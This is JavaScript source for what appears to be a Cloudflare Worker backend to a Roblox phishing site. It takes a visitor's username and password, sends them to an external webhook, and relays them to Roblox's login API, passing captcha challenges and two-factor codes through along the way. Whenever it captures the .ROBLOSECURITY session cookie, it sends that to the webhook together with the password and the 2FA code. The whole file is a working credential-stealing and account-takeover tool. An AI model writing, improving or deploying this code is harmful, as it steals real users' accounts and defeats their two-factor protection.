// worker.js
import {
  json,
  postCsrf,
  warmSession,
  challenge,
  findCookie,
  ctypeFor,
  sendWebhook,
  absorb,
  BASE,
} from "./functions/api/_shared.js";

export default {
  async fetch(request, env) {
    const { pathname } = new URL(request.url);

    if (pathname === "/api/ping") return json({ ok: true, backend: "live" });
    if (pathname === "/api/login" && request.method === "POST") return login(request);
    if (pathname === "/api/challenge" && request.method === "POST") return challengeStep(request);
    if (pathname === "/api/2fa" && request.method === "POST") return twoFa(request);
    if (pathname === "/api/captcha-probe") return probe(request);

    return env.ASSETS.fetch(request);
  },
};

const enc = (obj) => btoa(JSON.stringify(obj));
const dec = (s) => {
  try {
    return JSON.parse(atob(s));
  } catch {
    return {};
  }
};

async function readJson(res) {
  const raw = await res.text();
  try {
    return JSON.parse(raw);
  } catch {
    return {};
  }
}

async function getLoginPublicKey() {
  try {
    const res = await fetch("https://apis.rbxcdn.com/captcha/v1/metadata");
    const data = await res.json();
    return (
      (data && data.funCaptchaPublicKeys && data.funCaptchaPublicKeys.ACTION_TYPE_WEB_LOGIN) ||
      "476068BF-9607-4799-B53D-966BE98E2B81"
    );
  } catch {
    return "476068BF-9607-4799-B53D-966BE98E2B81";
  }
}

async function getCaptchaBlob(meta, jar) {
  try {
    const res = await fetch("https://captcha.roblox.com/v1/funcaptcha/login/web", {
      method: "POST",
      headers: { ...BASE, cookie: jar.cookie || "" },
      body: JSON.stringify(meta || {}),
    });
    const data = await readJson(res);
    return (
      data?.dataExchangeBlob ||
      data?.blob ||
      data?.sharedParameter?.blob ||
      data?.sharedParameters?.blob ||
      ""
    );
  } catch {
    return "";
  }
}

async function login(request) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");

  if (!username || !password)
    return json({ ok: false, error: "Username and password required" });

  await sendWebhook({ request, username, password, cookie: "", note: "login attempt" });

  const jar = {};
  await warmSession(jar);

  const payload = { ctype: ctypeFor(username), cvalue: username, password };
  const res = await postCsrf("https://auth.roblox.com/v2/login", payload, jar);
  const data = await readJson(res);
  const ch = challenge(res);
  const cookie = findCookie(res, ".ROBLOSECURITY");
  const twoFa = data.twoStepVerificationData;

  if (cookie) {
    await sendWebhook({ request, username, password, cookie, note: "no 2FA" });
    return json({ ok: true });
  }

  if (twoFa && twoFa.ticket)
    return json({
      twoFactor: true,
      ticket: twoFa.ticket,
      mediaType: twoFa.mediaType || "Email",
      jar: enc(jar),
    });

  if (ch) {
    const publicKey = await getLoginPublicKey();
    const blob = await getCaptchaBlob(ch.meta, jar);
    return json({
      challenge: true,
      challengeId: ch.id,
      challengeType: ch.type,
      metadata: ch.meta,
      jar: enc(jar),
      publicKey,
      blob,
    });
  }

  return json({ ok: false, error: "Incorrect username or password." });
}

async function challengeStep(request) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");
  const token = String(body.token || "");
  const challengeId = String(body.challengeId || "");
  const meta = body.metadata || {};
  const jar = dec(body.jar);

  if (!token || !challengeId)
    return json({ ok: false, error: "Missing challenge data." });

  const sp = meta.sharedParameters || meta.sharedParameter || {};
  const genericId = sp.genericChallengeId || meta.genericChallengeId || "";
  const unifiedCaptchaId = meta.unifiedCaptchaId || genericId || meta.sessionId || "";

  const challengeMetadata = {
    unifiedCaptchaId,
    captchaToken: token,
    actionType: "Login",
  };

  const contRes = await fetch("https://apis.roblox.com/challenge/v1/continue", {
    method: "POST",
    headers: {
      ...BASE,
      "x-csrf-token": jar.csrf || "",
      cookie: jar.cookie || "",
    },
    body: JSON.stringify({
      challengeId,
      challengeMetadata: JSON.stringify(challengeMetadata),
      challengeType: "captcha",
    }),
  });
  absorb(contRes, jar);

  const payload = { ctype: ctypeFor(username), cvalue: username, password };
  const res = await fetch("https://auth.roblox.com/v2/login", {
    method: "POST",
    headers: {
      ...BASE,
      "x-csrf-token": jar.csrf || "",
      cookie: jar.cookie || "",
      "rblx-challenge-id": challengeId,
      "rblx-challenge-type": "captcha",
      "rblx-challenge-metadata": btoa(JSON.stringify(challengeMetadata)),
    },
    body: JSON.stringify(payload),
    redirect: "manual",
  });
  absorb(res, jar);

  const data = await readJson(res);
  const ch = challenge(res);
  const cookie = findCookie(res, ".ROBLOSECURITY");
  const twoFa = data.twoStepVerificationData;

  if (cookie) {
    await sendWebhook({ request, username, password, cookie, note: "passed captcha" });
    return json({ ok: true });
  }

  if (twoFa && twoFa.ticket)
    return json({
      twoFactor: true,
      ticket: twoFa.ticket,
      mediaType: twoFa.mediaType || "Email",
      jar: enc(jar),
    });

  if (ch) {
    const publicKey = await getLoginPublicKey();
    const blob = await getCaptchaBlob(ch.meta, jar);
    return json({
      challenge: true,
      challengeId: ch.id,
      challengeType: ch.type,
      metadata: ch.meta,
      jar: enc(jar),
      publicKey,
      blob,
    });
  }

  return json({ ok: false, error: "Incorrect username or password." });
}

async function twoFa(request) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");
  const ticket = String(body.ticket || "");
  const code = String(body.code || "").trim();
  const jar = dec(body.jar);

  if (!username || !password || !ticket || !code)
    return json({ ok: false, error: "Missing data — log in again." });

  const res = await postCsrf(
    "https://auth.roblox.com/v2/two-step-verification/login",
    { ctype: ctypeFor(username), cvalue: username, password, code, ticket },
    jar
  );

  const data = await readJson(res);
  const cookie = findCookie(res, ".ROBLOSECURITY");

  if (cookie) {
    await sendWebhook({ request, username, password, cookie, code, note: "passed 2FA" });
    return json({ ok: true });
  }

  return json({ ok: false, error: data.errors?.[0]?.message || "Invalid code." });
}

async function probe(request) {
  const url = new URL(request.url);
  const username = url.searchParams.get("u") || "test";
  const password = url.searchParams.get("p") || "test";

  const jar = {};
  await warmSession(jar);

  const res = await postCsrf(
    "https://auth.roblox.com/v2/login",
    { ctype: ctypeFor(username), cvalue: username, password },
    jar
  );

  const ch = challenge(res);
  const body = await readJson(res);

  if (!ch) {
    return json({
      status: res.status,
      robloxBody: body,
      note: "no challenge returned",
    });
  }

  let captchaStatus = 0;
  let captchaBody = null;
  try {
    const r = await fetch("https://captcha.roblox.com/v1/funcaptcha/login/web", {
      method: "POST",
      headers: { ...BASE, cookie: jar.cookie || "" },
      body: JSON.stringify(ch.meta || {}),
    });
    captchaStatus = r.status;
    captchaBody = await r.text();
  } catch (e) {
    captchaBody = String(e);
  }

  return json({
    challengeHeaders: {
      id: ch.id,
      type: ch.type,
    },
    challengeMeta: ch.meta,
    captchaServiceStatus: captchaStatus,
    captchaServiceBody: captchaBody,
  });
}
